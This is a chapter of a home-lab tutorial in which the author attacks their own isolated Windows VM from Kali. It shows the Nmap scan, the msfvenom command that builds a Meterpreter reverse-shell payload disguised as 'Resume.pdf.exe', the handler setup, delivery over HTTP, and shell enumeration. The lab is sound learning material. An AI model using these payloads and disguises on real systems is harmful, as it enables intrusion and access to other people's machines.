# Chapter 3: Simulating an Attack — Recon to Post-Exploitation

[← Previous: Network Configuration](https://github.com/EihabKK/Cybersecurity-Home-Lab/blob/main/02-Network%20Configuration.md) | [Back to README](https://github.com/EihabKK/Cybersecurity-Home-Lab/blob/main/README.md)

With the lab networked and isolated, I ran a full attack from Kali against the Windows target: scanning it, building a disguised payload, delivering it, and getting a working shell.

## Objective
Simulate a realistic attack path, scan a target, create and deliver a malicious payload, gain remote access, and poke around the compromised machine, the way an attacker actually would.

## Lab Note: Firewall Disabled

Before starting, I turned off Windows Defender Firewall on the target (all three profiles).

<img width="1004" height="754" alt="image" src="https://github.com/user-attachments/assets/6bf50072-7a49-4e3c-9819-55dd1cfeaa07" />

This isn't realistic. A real target almost always has a firewall. I disabled it here to focus this exercise on the exploitation and delivery chain without also troubleshooting firewall rules. A more advanced version of this lab would keep the firewall on and work around it, which is closer to a real engagement.

---

## 1. Reconnaissance

### Objective
Before attacking anything, I needed to confirm the target was reachable and find out what was running on it.

### Steps

I confirmed connectivity with a quick ping from Kali to the Windows VM.

<img width="630" height="509" alt="image" src="https://github.com/user-attachments/assets/bbd1d8e7-f01b-4370-8114-42a17d6fcb2b" />

Then I ran an aggressive Nmap scan against it:

```bash
nmap -A 192.168.20.10 -Pn
```

```
PORT    STATE SERVICE      VERSION
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds?
```

<img width="631" height="367" alt="image" src="https://github.com/user-attachments/assets/ced8f0ef-9c91-4753-8fe4-827b544f5e9e" />

### Results
Nmap identified the host as Windows 10, with ports 135, 139, and 445 open, the ports used by RPC, NetBIOS, and SMB. It also picked up the NetBIOS name `HOMELAB`, confirming I had the right machine.

---

## 2. Weaponization and Delivery

### Objective
With the target confirmed, I built a payload and got it onto the Windows machine.

### Steps

**Building the payload**

I used `msfvenom` to generate a Meterpreter reverse TCP payload, pointed back at my Kali IP, and disguised it as a PDF by naming it `Resume.pdf.exe`:

```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp lhost=192.168.20.11 lport=4444 -f exe -o Resume.pdf.exe
```

<img width="946" height="120" alt="image" src="https://github.com/user-attachments/assets/35e203d0-d406-436c-96e8-58424bec8cc4" />

**Setting up the listener**

In `msfconsole`, I configured a handler to catch the connection once the payload runs:

```
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set lhost 192.168.20.11
set lport 4444
```

<img width="878" height="1372" alt="image" src="https://github.com/user-attachments/assets/43fd413f-4f80-42ff-bd62-d0f805003e56" />

**Hosting the payload**

I served the file over HTTP from Kali so I could download it from the Windows VM:

```bash
python3 -m http.server 9999
```

<img width="792" height="252" alt="image" src="https://github.com/user-attachments/assets/71fbc216-3c1d-4867-9a8a-9b9cf3c70051" />

**Downloading it on the target**

From the Windows VM, I browsed to `192.168.20.11:9999` and downloaded `Resume.pdf.exe` into the Downloads folder.

<img width="1016" height="757" alt="image" src="https://github.com/user-attachments/assets/f4427533-7ee9-42da-894b-9dc118a149dc" />

<img width="775" height="584" alt="image" src="https://github.com/user-attachments/assets/3315d0d1-227c-44cf-a7f0-2fae45d8252b" />

### Results
The payload was built, hosted, and successfully transferred to the target, disguised as a harmless-looking PDF.

---

## 3. Exploitation

### Objective
Run the payload on the target and confirm I had a live connection back to Kali.

### Steps

I ran the handler with `exploit`, then executed `Resume.pdf.exe` on the Windows VM. The handler caught the connection and opened a Meterpreter session.

```
msf exploit(multi/handler) > exploit
[*] Started reverse TCP handler on 192.168.20.11:4444
[*] Sending stage (255677 bytes) to 192.168.20.10
[*] Meterpreter session 1 opened (192.168.20.11:4444 → 192.168.20.10:56095)
```

<img width="978" height="586" alt="image" src="https://github.com/user-attachments/assets/7bbbf80c-c0cc-4785-9045-a577eba78563" />

I also confirmed the connection from the Windows side, using Task Manager's network tab to view active connections. It showed an established connection from `Resume.pdf.exe` to my Kali IP on port 4444.

<img width="1006" height="745" alt="image" src="https://github.com/user-attachments/assets/afcf0c08-c4c1-402d-a98f-4542584d4a77" />

### Results
A fully interactive Meterpreter session was open between Kali and the Windows VM.

---

## 4. Post-Exploitation

### Objective
Once inside, confirm what access the session has and gather basic information about the compromised machine.

### Steps

I dropped into a native shell from Meterpreter and ran a few standard enumeration commands:

```
meterpreter > shell
C:\Users\vboxuser\Downloads> net user
C:\Users\vboxuser\Downloads> ipconfig
C:\Users\vboxuser\Downloads> hostname
```

<img width="1064" height="1133" alt="image" src="https://github.com/user-attachments/assets/adb78a21-f535-4344-b09c-ebdd0778834c" />

### Results

| Command | Result |
|---|---|
| `net user` | Listed local accounts: Administrator, vboxuser, DefaultAccount, Guest, WDAGUtilityAccount |
| `ipconfig` | Confirmed IP 192.168.20.10/24, matching the Network Configuration chapter |
| `hostname` | Confirmed hostname `HomeLab` |

The session had enough access to enumerate local users and confirm the machine's identity, exactly what an attacker would check first after landing on a new host.

---

---

## Wrapping Up

That wraps up this lab. Over these chapters, I set up an isolated two-machine environment, simulated a basic attack chain from payload delivery to initial access, and verified each step from both the attacker and target sides.

Walking through the process end to end made clear how straightforward initial compromise and discovery can be when defenses aren't in place and why testing safely in a controlled lab is the best way to understand how these attacks actually behave.
